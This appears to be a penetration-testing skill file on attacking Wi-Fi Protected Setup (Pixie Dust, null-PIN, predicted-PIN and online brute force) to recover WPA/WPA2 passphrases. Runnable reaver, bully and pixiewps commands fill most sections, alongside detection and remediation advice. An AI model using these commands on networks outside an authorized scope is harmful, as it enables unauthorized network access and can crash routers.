---
name: godmode-wps
description: "Attack Wi-Fi Protected Setup (WPS) in authorized assessments to recover the WPA/WPA2 PSK via the 8-digit PIN: the Pixie Dust offline attack (pixiewps via reaver/bully) that exploits weak E-S1/E-S2 nonce entropy in vulnerable chipsets, online PIN brute force against the split 7+1-digit checksum keyspace, the null-PIN flaw, and vendor/known-default PIN prediction. Covers wash enumeration, WPS lockout handling, and when WPS beats cracking the handshake. Load when wash/airodump shows an AP with WPS enabled (and not permanently locked) and you want the PSK via WPS rather than handshake capture."
version: "1.0.0"
last_verified: "2026-12-25"
category: wireless
surface: "Wi-Fi WPS (WPA/WPA2-Personal)"
severity: high
difficulty: intermediate
triggers:
  - "wps attack"
  - "pixie dust"
  - "pixiewps"
  - "reaver"
  - "bully"
  - "wps pin brute force"
  - "wps null pin"
  - "recover psk via wps"
tags:
  - wireless
  - wps
  - pixie-dust
  - pin-brute
  - psk-recovery
mitre:
  - T1110.001
  - T1110.002
  - T1040
capec:
  - CAPEC-112
  - CAPEC-49
cwe:
  - CWE-330
  - CWE-331
  - CWE-521
  - CWE-287
tools:
  - reaver
  - bully
  - pixiewps
  - wash
  - airodump-ng
prerequisites:
  - godmode-rules-of-engagement
  - godmode-wifi-recon
related:
  - godmode-wifi
  - godmode-wpa2-psk
  - godmode-evil-twin
authorization: required
sources:
  - title: "pixiewps — project (offline WPS PIN recovery)"
    url: "https://github.com/wiire-a/pixiewps"
    kind: tool
  - title: "pixiewps — FAQ / how it works"
    url: "https://github.com/wiire-a/pixiewps/wiki/FAQ"
    kind: tool
  - title: "reaver-wps-fork-t6x (reaver + wash + pixiewps integration)"
    url: "https://github.com/t6x/reaver-wps-fork-t6x"
    kind: tool
  - title: "Dominique Bongard — Offline bruteforce attack on WPS (Pixie Dust, 2014)"
    url: "https://archive.org/details/2014-bongard-pixie-dust"
    date: "2014-08"
    kind: talk
  - title: "Kali — pixiewps tool documentation"
    url: "https://www.kali.org/tools/pixiewps/"
    kind: docs
  - title: "HackTricks — Pentesting Wifi (WPS)"
    url: "https://book.hacktricks.xyz/generic-methodologies-and-resources/pentesting-wifi"
    kind: research
---

# Wi-Fi Protected Setup (WPS) — PIN & Pixie Dust Attacks

WPS was meant to make joining a Wi-Fi network easy; instead it added a parallel, often-weaker path to the WPA/WPA2 PSK. The external-registrar PIN method authenticates with an **8-digit PIN** (really 7 digits + 1 checksum) that is validated in **two halves**, collapsing the keyspace from 10^7 to ~**11,000** guesses — and worse, many chipsets generate the protocol nonces with so little entropy that the PIN can be recovered **offline from a single exchange** (Pixie Dust). When WPS is enabled and not permanently locked, it is frequently the fastest route to the PSK — faster than cracking a captured handshake (`godmode-wpa2-psk`).

> **Authorization & RF:** WPS attacks **transmit** (EAPOL/WPS exchanges, sometimes deauth) and can lock out or crash fragile APs — explicitly authorized targets only, and be ready for AP WPS lockouts. Recovering the PSK grants full network access; stay in scope. See `godmode-rules-of-engagement` and `godmode-wifi`.

## Quick Workflow

1. **Enumerate WPS** (`godmode-wifi-recon`): `wash -i wlan0mon` → note BSSID, channel, WPS version, and **Locked** status.
2. **Try Pixie Dust first** (offline, fast, quiet) — one exchange; if the chipset is vulnerable, PIN in seconds–minutes.
3. **If Pixie fails**, consider **null-PIN** and **known/predicted vendor PINs** (near-zero cost).
4. **Online PIN brute** only if the above fail and the AP isn't rate-limiting/locking — slow and noisy.
5. **Recover the PSK** (reaver prints the WPA PSK once the PIN is found).
6. **Prove impact** (authorized connect) and **report** (disable WPS).

---

## Enumeration

```bash
# list WPS-capable APs and whether WPS is LOCKED (locked = online brute won't work; Pixie may still)
sudo wash -i wlan0mon
# columns: BSSID | Ch | RSSI | WPS Version | WPS Locked | ESSID
# WPS 1.0 and some 2.0 APs are candidates; "Locked: Yes" blocks online PIN brute
```

Pick targets where `Locked = No` (online brute viable) — but note Pixie Dust uses a single transaction and can work even on some rate-limited APs.

---

## Attack 1 — Pixie Dust (offline, preferred)

Discovered by Dominique Bongard (2014). The WPS registration exchange includes two hashes (E-Hash1, E-Hash2) computed from secret nonces **E-S1** and **E-S2**. On vulnerable chipsets (Ralink, Broadcom, Realtek, and others with weak/known PRNG state), E-S1/E-S2 are predictable (often zero, or derived from a weak seed), so **pixiewps** can brute-force them **offline** and recover the PIN from a single captured exchange — no 11,000-guess online grind.

```bash
# reaver drives the WPS exchange AND runs pixiewps automatically (-K / --pixie-dust)
sudo reaver -i wlan0mon -b <BSSID> -c <CH> -K 1 -vvv
#   -K 1  : attempt Pixie Dust
#   on success reaver recovers the PIN, then the WPA PSK

# bully equivalent
sudo bully -b <BSSID> -c <CH> -d wlan0mon        # -d = pixiewps/pixie-dust mode

# manual: capture the exchange values, then feed pixiewps directly
#   (reaver -vvv prints PKE, PKR, E-Hash1, E-Hash2, AuthKey, E-Nonce, R-Nonce)
pixiewps -e <PKE> -r <PKR> -s <E-Hash1> -z <E-Hash2> -a <AuthKey> -n <E-Nonce>
```

Pixie is fast (seconds–minutes), quiet (one transaction), and often survives AP rate-limiting. It only works on **vulnerable chipsets**, so it either works quickly or not at all — try it first.

---

## Attack 2 — Null PIN

Some APs (certain firmware) accept an **empty/null PIN** for the external registrar, authenticating instantly:

```bash
# reaver with an empty pin
sudo reaver -i wlan0mon -b <BSSID> -c <CH> -p '' -vvv
```

Near-zero cost — worth a single attempt before any brute force.

---

## Attack 3 — Known / Predicted (Vendor) PINs

Many vendors derive the default WPS PIN from the BSSID/serial (e.g. **ComputePIN**, **EasyBox**, **Arcadyan** algorithms). Tools ship databases/generators of these:

```bash
# reaver fork and tools like "wps-pin"/"OneShot" compute likely PINs from the BSSID
# try a short list of predicted/default PINs before a full brute
sudo reaver -i wlan0mon -b <BSSID> -c <CH> -p <PREDICTED_PIN> -vvv
```

A correct guess is instant; this costs only a few attempts and dodges lockout.

---

## Attack 4 — Online PIN Brute Force (last resort)

Exploits the split-half validation: the AP reveals whether the **first 4 digits** are correct (via a distinct NACK), then you brute the **last 3** (+ checksum). Worst case ~**11,000** attempts, not 10^7.

```bash
# resumable online brute; reaver saves state so you can continue after a lockout
sudo reaver -i wlan0mon -b <BSSID> -c <CH> -vvv
#   useful flags:
#   -d <sec>   delay between attempts (reduce lockouts)
#   -t <sec>   receive timeout
#   -l <sec>   lockout wait when the AP rate-limits
#   -N         don't send NACK packets (some APs)
#   --dh-small/-S  small DH keys (faster on some APs)
#   reaver stores session -> resume later from where it stopped
sudo bully -b <BSSID> -c <CH> wlan0mon           # alternative engine
```

Online brute is **slow (hours–days)** and **noisy**, and modern APs lock WPS after a few failures. Only after Pixie/null/predicted have failed and the AP tolerates it.

---

## Current Techniques & Recent CVEs

| Date | Technique | Applies to | Notes |
|---|---|---|---|
| 2014-08 | **Pixie Dust** (offline nonce brute) | APs with weak E-S1/E-S2 PRNG (many Ralink/Broadcom/Realtek) | Bongard; collapses PIN recovery to seconds–minutes offline |
| ongoing | **Split 7+1 keyspace online brute** (~11k) | WPS external registrar, not locked | reaver/bully; defeated by lockout/rate-limit |
| ongoing | **Null-PIN & vendor-default/ComputePIN prediction** | specific firmware/vendors | near-zero-cost checks before brute |
| note | **WPS not applicable to WPA3-SAE** | WPS is a WPA/WPA2-era feature | WPA3 uses DPP/Easy Connect instead — see `godmode-wpa3-sae` |

No fabricated CVEs: Pixie Dust is a class of weak-PRNG implementation flaws across many devices rather than a single CVE; cite the vendor/firmware when reporting a specific affected model.

## Proving Impact (Safe PoC)

- The PoC is the **recovered WPS PIN and the WPA PSK** reaver prints — demonstrate an authorized connection to the SSID, screenshot the reaver output (PIN + PSK) with a timestamp.
- Do not reconfigure the AP or stay associated beyond proof; disconnect after.
- Note that recovering the PIN means the PSK **cannot be fixed by changing the passphrase alone** — the PIN path persists until WPS is disabled (strong remediation point).

## Detection / Defender View

- **WPS registration floods:** many EAP-WSC / M1–M7 exchanges from one client, or repeated WPS auth failures → WIDS/AP logs; APs increment a WPS failure counter and **lock WPS** (the visible defense).
- **AP lockout events** in logs are a direct indicator of an online brute (reaver/bully).
- **Pixie Dust is quiet** — a single, normal-looking registration exchange — so it's hard to catch in flight; detection is weak, prevention (disable WPS) is the answer.
- **Deauth** (if used to free the channel) shows the usual deauth signature.
- Enterprise WIPS (Cisco/Aruba/Mist) can flag the presence of WPS itself as a policy violation.

## Remediation

- **Disable WPS entirely** — the only complete fix (covers Pixie Dust, null-PIN, prediction, and brute). The external-registrar PIN method especially must be off.
- If WPS is truly required for provisioning, use **push-button (PBC) only**, time-limited, and never the always-on PIN registrar.
- **Patch firmware** so nonces use a proper CSPRNG (mitigates Pixie Dust) — but disabling WPS is still preferred.
- **AP lockout/rate-limiting** slows online brute but does **not** stop Pixie Dust — don't rely on it.
- Pair with **strong PSK + PMF** and consider **WPA3** (no WPS; uses DPP/Easy Connect).

## Engagement Cheatsheet

```bash
# enumerate
sudo wash -i wlan0mon
# 1. Pixie Dust first (offline, fast)
sudo reaver -i wlan0mon -b <BSSID> -c <CH> -K 1 -vvv
# 2. null-PIN
sudo reaver -i wlan0mon -b <BSSID> -c <CH> -p '' -vvv
# 3. predicted/vendor-default PIN
sudo reaver -i wlan0mon -b <BSSID> -c <CH> -p <PREDICTED_PIN> -vvv
# 4. online brute (last resort, resumable)
sudo reaver -i wlan0mon -b <BSSID> -c <CH> -d 15 -l 300 -vvv
# on success: reaver prints the WPS PIN and the WPA PSK -> authorized connect -> report "disable WPS"
```

## Pitfalls & OPSEC

- **Try Pixie Dust first** — it's offline, fast, quiet, and chipset-dependent (works quickly or not at all). Don't start with the online brute.
- **Lockouts:** online brute trips AP WPS lockout fast; use `-d`/`-l` delays, respect it, and resume later. Some APs lock permanently until reboot.
- **Fragile APs:** heavy WPS hammering can crash/DoS cheap routers — unintended availability impact; go gently and only in scope.
- **Locked WPS** blocks online brute but **Pixie Dust may still work** (single transaction) — still worth one attempt.
- **Signal quality matters** — WPS exchanges are chatty; weak RSSI causes timeouts and false "not vulnerable" results. Get closer / better antenna (`godmode-wifi-recon`).
- **WPA3 has no WPS** — don't look for it on SAE-only networks.

## Key References

- ATT&CK: T1110.001 (Password Guessing), T1110.002 (Password Cracking), T1040 (Network Sniffing); CWE-330/331 (insufficient randomness), CWE-521, CWE-287; CAPEC-112/49.
- pixiewps — https://github.com/wiire-a/pixiewps  (FAQ: https://github.com/wiire-a/pixiewps/wiki/FAQ)
- reaver-wps-fork-t6x — https://github.com/t6x/reaver-wps-fork-t6x
- Bongard — Offline bruteforce attack on WPS (Pixie Dust, 2014) — https://archive.org/details/2014-bongard-pixie-dust
- Kali — pixiewps — https://www.kali.org/tools/pixiewps/
- HackTricks — Pentesting Wifi — https://book.hacktricks.xyz/generic-methodologies-and-resources/pentesting-wifi
